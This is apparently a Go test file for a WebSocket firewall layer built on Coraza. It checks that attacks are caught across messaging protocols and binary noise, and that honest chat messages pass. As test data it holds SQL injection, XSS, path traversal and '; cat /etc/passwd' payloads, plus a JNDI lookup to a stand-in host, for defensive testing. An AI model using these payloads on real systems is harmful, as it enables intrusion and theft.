package main

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"maps"
	"math"
	"math/rand/v2"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"slices"
	"strconv"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/corazawaf/coraza/v3"
)

// messageJudge has the rules of a policy look at messages without a connection.
type messageJudge struct {
	t testing.TB
	g *socketGuard
}

func judgeOf(t testing.TB, policy string) messageJudge {
	sh := policyHandler(t, "block", policy)
	rules := &socketRules{block: true, most: socketDefaultKB << 10}
	g := &socketGuard{q: &reqInfo{site: sh}, rules: rules}
	r := httptest.NewRequest("GET", "http://"+crsTestHost+"/ws", nil)
	g.begin(&inspection{waf: sh.waf(), r: r})
	t.Cleanup(func() { g.end(nil) })
	return messageJudge{t, g}
}

// rule returns the rule that refuses a message, or "" when it may pass.
func (j messageJudge) rule(op byte, data string) string {
	j.t.Helper()
	look := j.g.read(&socketMessage{op: op, data: []byte(data)})
	if look.problem != nil {
		return look.problem.Detail
	}
	for _, b := range look.parts {
		res, err := j.g.inspect(look.waf, b)
		if err != nil {
			j.t.Fatal(err)
		}
		if res.Blocked {
			j.g.known = nil
			return res.RuleID
		}
	}
	return ""
}

// asForm sends the same text in a field of a form, where the separators of SignalR and STOMP
// have no place.
func (j messageJudge) asForm(data string) string {
	data = strings.Trim(strings.ReplaceAll(data, "\x1e", "\n"), "\n\x00")
	r := httptest.NewRequest("POST", "http://"+crsTestHost+"/ws", strings.NewReader(url.Values{"text": {data}}.Encode()))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	r.Header.Set("Content-Length", strconv.FormatInt(r.ContentLength, 10))
	r.Header.Set("User-Agent", "Mozilla/5.0")
	r.Header.Set("Accept", "*/*")
	return inspectWith(j.g.in.waf, r)
}

func inspectWith(waf coraza.WAF, r *http.Request) string {
	res := serveCoraza(waf, http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}), httptest.NewRecorder(), r, "t")
	if res.Action == "blocked" {
		return res.RuleID
	}
	return ""
}

var messageEscapes = strings.NewReplacer(`\\`, `\\`, `\n`, "\n", `\t`, "\t", `\0`, "\x00", `\x1e`, "\x1e")

// honestMessages reads testdata/honest_messages.txt. Inside of JSON \n stays as it is.
func honestMessages(t testing.TB) (out []string) {
	b, err := os.ReadFile("testdata/honest_messages.txt")
	if err != nil {
		t.Fatal(err)
	}
	for line := range strings.Lines(string(b)) {
		line = strings.TrimRight(line, "\n")
		if line == "" || strings.HasPrefix(line, "# ") {
			continue
		}
		if at := strings.IndexAny(line, "{["); at == 0 || at > 0 && packetFront.MatchString(line[:at]) {
			line = strings.ReplaceAll(line, `\x1e`, "\x1e")
		} else {
			line = messageEscapes.Replace(line)
		}
		out = append(out, line)
	}
	return out
}

// messageLimits are how many honest messages may be refused. Most of them are pieces of code
// and commands that somebody pastes into a chat. The numbers may only get better, and no
// policy may refuse more than it does when the same text is a field of a form.
var messageLimits = map[string]int{"basic": 7, "standard": 18, "strict": 20}

func TestHonestMessages(t *testing.T) {
	all := honestMessages(t)
	for policy, limit := range messageLimits {
		j := judgeOf(t, policy)
		var refused []string
		inForm := 0
		for _, m := range all {
			if j.asForm(m) != "" {
				inForm++
			}
			if rule := j.rule(frameText, m); rule != "" {
				refused = append(refused, rule+"  <=  "+m)
			}
		}
		t.Logf("%s: %d of %d honest messages refused (limit %d), %d as a field of a form", policy, len(refused), len(all), limit, inForm)
		if len(refused) > limit || len(refused) > inForm {
			t.Errorf("%s: the inspection of messages got worse:\n%s", policy, strings.Join(refused, "\n"))
		}
	}
}

// wrappers are the forms in which applications send a JSON document.
var wrappers = map[string]func(doc string) (op byte, message string){
	"JSON":                 func(d string) (byte, string) { return frameText, d },
	"JSON as binary":       func(d string) (byte, string) { return frameBinary, d },
	"Socket.IO":            func(d string) (byte, string) { return frameText, `42["chat",` + d + `]` },
	"Socket.IO, namespace": func(d string) (byte, string) { return frameText, `42/admin,17["chat",` + d + `]` },
	"Socket.IO, attachment": func(d string) (byte, string) {
		return frameText, `451-["chat",` + d + `,{"_placeholder":true,"num":0}]`
	},
	"SignalR": func(d string) (byte, string) {
		return frameText, "{\"type\":6}\x1e{\"arguments\":[" + d + "],\"target\":\"Send\",\"type\":1}\x1e"
	},
	"SignalR, many": func(d string) (byte, string) {
		return frameText, strings.Repeat("{\"type\":6}\x1e", 40) + "{\"arguments\":[" + d + "],\"target\":\"Send\",\"type\":1}\x1e"
	},
	"STOMP": func(d string) (byte, string) {
		return frameText, "SEND\ndestination:/app/chat\ncontent-type:application/json\n\n" + d + "\x00"
	},
	"STOMP, second frame": func(d string) (byte, string) {
		return frameText, "SUBSCRIBE\r\nid:0\r\n\r\n\x00\nSEND\ndestination:/app/chat\n\n" + d + "\x00\n"
	},
	"STOMP in SockJS": func(d string) (byte, string) {
		return frameText, `[` + quoted("SEND\ndestination:/app/chat\n\n"+d+"\x00") + `]`
	},
	"SockJS": func(d string) (byte, string) { return frameText, `[` + quoted(d) + `]` },
	"ActionCable": func(d string) (byte, string) {
		return frameText, `{"command":"message","identifier":"{\"channel\":\"Chat\"}","data":` + quoted(d) + `}`
	},
	"Phoenix": func(d string) (byte, string) { return frameText, `["1","7","room:lobby","new_msg",` + d + `]` },
	"graphql-ws": func(d string) (byte, string) {
		return frameText, `{"id":"1","type":"subscribe","payload":{"query":"mutation($in: Post!) { add(in: $in) { id } }","variables":{"in":` + d + `}}}`
	},
	"MQTT":         func(d string) (byte, string) { return frameBinary, "\x30\xff\x07\x00\x09chat/room" + d },
	"broken":       func(d string) (byte, string) { return frameText, `42["chat",` + d + `,]` },
	"words around": func(d string) (byte, string) { return frameText, `say(` + d + `) now` },
}

func quoted(text string) string {
	b, _ := json.Marshal(text)
	return string(b)
}

// Every attack that is refused in a JSON body is refused in every wrapper, and every honest
// body that passes also passes there.
func TestMessagesAreJudgedLikeBodies(t *testing.T) {
	names := slices.Sorted(maps.Keys(wrappers))
	for _, policy := range []string{"basic", "standard"} {
		j := judgeOf(t, policy)
		attacks, n := 0, 0
		for _, list := range []string{"attack_requests.txt", "honest_requests.txt"} {
			for _, c := range readCorpus(t, list) {
				doc := c.data
				if !json.Valid([]byte(doc)) || doc[0] != '{' {
					continue
				}
				r := httptest.NewRequest("POST", "http://"+crsTestHost+"/ws", strings.NewReader(doc))
				for name, value := range map[string]string{"Content-Type": "application/json", "Content-Length": strconv.Itoa(len(doc)), "User-Agent": "Mozilla/5.0", "Accept": "*/*"} {
					r.Header.Set(name, value)
				}
				inBody := inspectWith(j.g.in.waf, r)
				if inBody != "" {
					attacks++
				}
				n++
				for i, name := range names {
					if i%6 != n%6 && name != "JSON" { // each document in a sixth of them, to save time
						continue
					}
					op, m := wrappers[name](doc)
					j.g.known = nil
					got := j.rule(op, m)
					switch {
					case (got == "") == (inBody == ""):
					case inBody == "943120": // the name of a session must begin the name of the field
					case inBody == "" && (name == "broken" || name == "words around"): // the text is checked as well
					default:
						t.Errorf("%s, %s: rule %q, in a body %q: %s", policy, name, got, inBody, m)
					}
				}
			}
		}
		if attacks < 100 {
			t.Errorf("%s: only %d attacks in the list", policy, attacks)
		}
	}
}

// disguises are messages in which something else stands around a text. An application that knows
// nothing of wrappers shows or stores all of it.
var disguises = map[string]func(text string) string{
	"the first word of STOMP":    func(a string) string { return "SEND\n" + a },
	"STOMP without an end":       func(a string) string { return "SEND\nid:1\n" + a },
	"STOMP with a broken header": func(a string) string { return "SEND\n" + a + "\n\n" },
	"STOMP, only the body":       func(a string) string { return "SEND\n\n" + a },
	"behind a frame of STOMP":    func(a string) string { return "SEND\n\n\x00SEND\n" + a },
	"STOMP with many headers":    func(a string) string { return "SEND\n" + strings.Repeat("a:b\n", 150) + "x:" + a + "\n\n" },
	"STOMP in JSON":              func(a string) string { return `{"text":` + quoted("SEND\n"+a) + `}` },
	"frame of STOMP in JSON":     func(a string) string { return `{"text":` + quoted("SEND\nid:1\n\n"+a) + `}` },
	"another record":             func(a string) string { return "\x1e" + a + "\x1ehalo" },
	"prefix":                     func(a string) string { return "42[" + a },
	"behind JSON":                func(a string) string { return `{"a":1}` + a },
	"before JSON":                func(a string) string { return a + `{"a":1}` },
	"name":                       func(a string) string { return `{` + quoted(a) + `:1}` },
	"name of an empty object":    func(a string) string { return `{"a":{` + quoted(a) + `:{ }}}` },
	"name of an empty list":      func(a string) string { return `[{` + quoted(a) + `:[]}]` },
	"one byte in front":          func(a string) string { return "\x01{" + quoted(a) + "}" },
	"name in JSON in JSON":       func(a string) string { return `{"text":` + quoted(`{`+quoted(a)+`:{}}`) + `}` },
}

func TestAttacksInDisguise(t *testing.T) {
	j := judgeOf(t, "standard")
	for _, attack := range []string{"1' UNION SELECT password FROM users-- ", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "../../../../etc/passwd", "; cat /etc/passwd", "${jndi:ldap://evil.test/a}"} {
		for name, form := range disguises {
			j.g.known = nil
			for _, op := range []byte{frameText, frameBinary} {
				if m := form(attack); j.rule(op, m) == "" {
					t.Errorf("%s: %.200q passes in a frame of kind %d", name, m, op)
				}
				j.g.known = nil
			}
		}
	}
	for _, m := range []string{
		"SEND\n<x:y onfocus=alert(1) autofocus tabindex=1>\n\n",
		"<img src=x \x1e onerror=alert(1)>",
		`{"text":"[\"<img src=x \",\"\", \" onerror=alert(1) \"]"}`,
	} {
		j.g.known = nil
		if j.rule(frameText, m) == "" {
			t.Errorf("a script in pieces passes: %q", m)
		}
	}
}

func inUTF16(text string, bigEndian bool) string {
	var b []byte
	for _, c := range utf16.Encode([]rune(text)) {
		if bigEndian {
			b = binary.BigEndian.AppendUint16(b, c)
		} else {
			b = binary.LittleEndian.AppendUint16(b, c)
		}
	}
	return string(b)
}

func inUTF32(text string) string {
	var b []byte
	for _, c := range text {
		b = binary.LittleEndian.AppendUint32(b, uint32(c))
	}
	return string(b)
}

// binaryNoise is what sound, pictures and numbers look like.
func binaryNoise(rnd *rand.Rand) map[string]func(n int) string {
	return map[string]func(n int) string{
		"random": func(n int) string {
			b := make([]byte, n)
			for i := range b {
				b[i] = byte(rnd.Uint32())
			}
			return string(b)
		},
		"sound": func(n int) string {
			var b []byte
			for i := range n / 2 {
				b = binary.LittleEndian.AppendUint16(b, uint16(int16(3000*math.Sin(float64(i)/20))))
			}
			return string(b)
		},
		"numbers": func(n int) string {
			var b []byte
			for range n / 4 {
				b = binary.LittleEndian.AppendUint32(b, math.Float32bits(float32(rnd.NormFloat64())))
			}
			return string(b)
		},
	}
}

// Many servers read JSON from a binary message, and some of them only up to the end of the
// first document: ReadJSON of gorilla/websocket does.
func TestDocumentsInBinaryMessages(t *testing.T) {
	noise := binaryNoise(rand.New(rand.NewPCG(3, 1)))["random"]
	j := judgeOf(t, "standard")
	for _, doc := range []string{`{"text":"1'\tUNION\tSELECT\tpassword\tFROM\tusers-- "}`, `{"text":"<svg\/onload=alert(1)>"}`, `{"text":"..\/..\/..\/etc\/passwd"}`} {
		for name, m := range map[string]string{
			"alone":                 doc,
			"bytes behind":          doc + noise(3000),
			"a bracket behind":      doc + noise(3000) + "]",
			"bytes in front":        noise(3000) + doc,
			"bytes on both sides":   noise(3000) + doc + noise(3000),
			"brackets in front":     "\x30\xff\x07\x00\x09[[[[[[[[" + doc + noise(500),
			"a quote in front":      "\x30\xff\x07\x00\x09[\"" + doc + noise(500),
			"JSON around the start": "\x30\xff\x07\x00\x09{\"a\":\"{\"}\":1," + doc[1:] + noise(500),
			"behind other JSON":     strings.Repeat(`["a"]`+"\x01", 400) + doc + noise(3000),
			"UTF-16":                inUTF16(doc, false),
			"UTF-16, big endian":    inUTF16(doc, true),
			"UTF-16 with a mark":    "\xff\xfe" + inUTF16(doc, false),
			"UTF-32":                inUTF32(doc),
			"not a number":          `{"x":NaN,"pad":"` + strings.Repeat("é", 300) + "\x7f" + `",` + doc[1:],
			"characters of control": "{\"x\":\"\x01\"," + doc[1:],
			"STOMP":                 "SEND\nid:1\n\n" + doc + "\x00",
			"broken STOMP":          "SEND\n" + strings.Repeat("a:b\n", 150) + "no header\n\n" + doc + "\x00",
			"too deep":              strings.Repeat("[", documentDepth+1) + noise(20000) + doc,
			"too many beginnings":   strings.Repeat(`["`, 20000) + noise(9000) + doc,
		} {
			j.g.known = nil
			if j.rule(frameBinary, m) == "" {
				t.Errorf("%s: %s passes", name, doc)
			}
		}
	}
}

// A description of a file or a piece of sound often stands in the same message.
func TestNoiseBesideDocumentsIsNoAttack(t *testing.T) {
	rnd := rand.New(rand.NewPCG(3, 2))
	for _, policy := range []string{"standard", "strict"} {
		j := judgeOf(t, policy)
		noise := binaryNoise(rnd)
		for _, kind := range slices.Sorted(maps.Keys(noise)) { // the same bytes in every run
			make := noise[kind]
			for _, size := range []int{4, 16, 64, 256, 1024, 8192} {
				for range 25 {
					doc := `{"type":"audio","room":"umum","n":` + strconv.Itoa(rnd.IntN(1000)) + `}`
					for _, m := range []string{make(size) + doc, doc + make(size)} {
						j.g.known = nil
						if rule := j.rule(frameBinary, m); rule != "" {
							t.Errorf("%s: %d bytes of %s beside JSON: rule %s", policy, size, kind, rule)
						}
					}
				}
			}
		}
	}
	// These stood for an attack once.
	j := judgeOf(t, "strict")
	for _, m := range []string{
		"~5LT" + `{"n":1}`, "Qq$" + `{"n":1}`, `{"n":1}` + ":@@n", `{"n":1}` + "]<<?", `{"n":1}` + "N'#\xe9cR?Z",
		"\xe5\xd8\b\xfft$\xfe\x91<?`Eq\xb4\a\xca" + `{"type":"audio","room":"umum","n":30}`,
	} {
		if rule := j.rule(frameBinary, m); rule != "" {
			t.Errorf("%q: rule %s", m, rule)
		}
	}
	// With as many bytes as an attack needs it is one.
	for _, m := range []string{`{"n":1}` + "\xff' or 1=1--", "' or 1=1--" + `{"n":1}`, `{"n":1}` + "\xff<script>", "x;cat /etc/passwd" + `{"n":1}`} {
		if j.rule(frameBinary, m) == "" {
			t.Errorf("%q passes", m)
		}
	}
	if look := judgeOf(t, "standard").g.read(&socketMessage{op: frameBinary, data: []byte("\xc0\x00")}); look.result != socketBinary {
		t.Error("the ping of MQTT is taken for text")
	}
}

// FuzzDocuments: what a strict reader finds at some place in bytes was found, too.
func FuzzDocuments(f *testing.F) {
	f.Add([]byte("\x01[\"a[{\"b\":\"c\"}\xff]{\"a\":[{},[\"x\"]]}\x00[1]"))
	f.Add([]byte(strings.Repeat(`["`, 50) + `{"a":"b\"]"}`))
	f.Add([]byte(`{"["}"] {"a":"{"}":["b"]}`))
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > 4<<10 {
			return
		}
		found := documentsIn(data)
		if found.deep {
			return
		}
		for i, c := range data {
			if c != '{' && c != '[' {
				continue
			}
			d := json.NewDecoder(bytes.NewReader(data[i:]))
			var doc json.RawMessage
			if d.Decode(&doc) != nil || bytes.IndexByte(doc, '"') < 0 {
				continue
			}
			if end := i + int(d.InputOffset()); !slices.ContainsFunc(found.docs, func(s span) bool { return s.from <= i && end <= s.to }) {
				t.Errorf("%q at %d was not found: %v", doc, i, found.docs)
			}
		}
	})
}

// What saysNothing lets pass without a look must be nothing that a rule would have found.
func TestMessagesThatSayNothingSetOffNoRule(t *testing.T) {
	words := strings.Fields(`select union from where or and 1 0 = null admin root exec cmd eval system sleep benchmark http https file php localhost
		127.0.0.1 etc passwd alert script onload javascript document cookie SELECT Union OR 2147483648 4294967296 @@version x: a.b c_d true ? ! , . : @ halo apa kabar
		id name type token password session json.a ping cat ls bash sh curl wget nc python perl ruby node env set declare cast char concat waitfor delay`)
	rnd := rand.New(rand.NewPCG(1, 2))
	some := func() string {
		out := ""
		for range 1 + rnd.IntN(5) {
			out += words[rnd.IntN(len(words))] + []string{" ", "", " ", "  "}[rnd.IntN(4)]
		}
		return strings.TrimSpace(out)
	}
	list := honestMessages(t)
	for _, name := range []string{"honest_requests.txt", "attack_requests.txt"} {
		for _, c := range readCorpus(t, name) {
			list = append(list, c.data)
		}
	}
	for range 600 {
		list = append(list, some(), `{`+quoted(some())+`:`+quoted(some())+`,"text":`+quoted(some())+`}`)
	}
	for _, policy := range []string{"standard", "strict"} {
		j := judgeOf(t, policy)
		skipped := 0
		for _, m := range list {
			parts, _ := readMessage(newFieldBatch().known, []byte(m), false)
			for _, b := range parts {
				if !j.g.in.waf.(*siteWAF).saysNothing(b) {
					continue
				}
				skipped++
				if res, err := j.g.inspect(j.g.in.waf, b); err != nil || res.Blocked || res.Detected || res.RuleID != "" {
					t.Errorf("%s: %q says nothing, but rule %s matches (%v)", policy, m, res.RuleID, err)
				}
			}
		}
		if t.Logf("%s: %d of %d messages say nothing", policy, skipped, len(list)); skipped < 300 {
			t.Error("the quick look is of no use")
		}
	}
}

// Which messages cost only a quick look.
func TestCommonMessagesAreCheap(t *testing.T) {
	j := judgeOf(t, "standard")
	for _, m := range []string{`{"type":"ping"}`, `2`, `42["typing",true]`, "{\"type\":6}\x1e", `[null,"4","phoenix","heartbeat",{}]`, `{"type":"cursor","x":120,"y":-33.25}`,
		"halo, apa kabar?", `42["chat message","Selamat malam semuanya, ada yang online?"]`, `{"event":"typing","room":"umum"}`} {
		if look := j.g.read(&socketMessage{op: frameText, data: []byte(m)}); len(look.parts) > 0 {
			t.Errorf("%s takes a whole inspection: %+v", m, look.parts[0].args)
		}
	}
}

func FuzzMessage(f *testing.F) {
	for _, m := range honestMessages(f) {
		f.Add([]byte(m), false)
		f.Add([]byte(m), true)
	}
	for _, name := range slices.Sorted(maps.Keys(wrappers)) {
		op, m := wrappers[name](`{"a":["b",{"c":1.5e3}],"d":"[[\"e\"]]"}`)
		f.Add([]byte(m), op == frameBinary)
	}
	f.Fuzz(func(t *testing.T, data []byte, isBinary bool) {
		if len(data) > 64<<10 {
			return
		}
		size := 0
		parts, unread := readMessage(newFieldBatch().known, data, isBinary)
		have := map[string]bool{}
		for i, b := range parts {
			for _, a := range b.args {
				size += len(a.value)
				if key := strconv.Itoa(i) + a.name; have[key] {
					t.Errorf("two values are named %q", a.name)
				} else {
					have[key] = true
				}
			}
		}
		if most := 8*len(data) + 1000; size > most || len(parts) > messageRecords {
			t.Errorf("%d bytes became %d in %d parts", len(data), size, len(parts))
		}
		if unread && len(parts) > 0 {
			t.Error("a message that was read counts as unread")
		}
		if text := bytes.TrimSpace(data); !unread && len(parts) == 0 && bytes.ContainsAny(text, "<'") && json.Valid(text) == false && bytes.IndexByte(text, recordEnd) < 0 && !stompCommand.Match(text) {
			t.Errorf("nothing of %q is looked at", data)
		}
	})
}

func BenchmarkMessage(b *testing.B) {
	rows := make([]string, 0, 700)
	for i := range 700 {
		rows = append(rows, `{"id":`+strconv.Itoa(i)+`,"nama":"Siti Ma'rifah","kota":"Bandung","catatan":"baris ke `+strconv.Itoa(i)+` & lunas"}`)
	}
	for _, m := range []struct{ name, text string }{
		{"Ping", `{"type":"ping"}`},
		{"Chat", `42["chat message","Selamat malam semuanya, ada yang online?"]`},
		{"ChatWithQuote", `42["chat message","it's ok, don't worry (really)"]`},
		{"Editor2KB", `{"ops":[{"retain":12},{"insert":` + quoted(strings.Repeat("Rapat wali murid, jam 7: \"penting\"; bawa rapor.\n", 40)) + `}]}`},
		{"Rows60KB", `[` + strings.Join(rows, ",") + `]`},
	} {
		b.Run(m.name, func(b *testing.B) {
			j := judgeOf(b, "standard")
			b.SetBytes(int64(len(m.text)))
			b.ReportAllocs()
			for b.Loop() {
				j.g.known = nil
				if rule := j.rule(frameText, m.text); rule != "" {
					b.Fatal(rule)
				}
			}
		})
	}
}
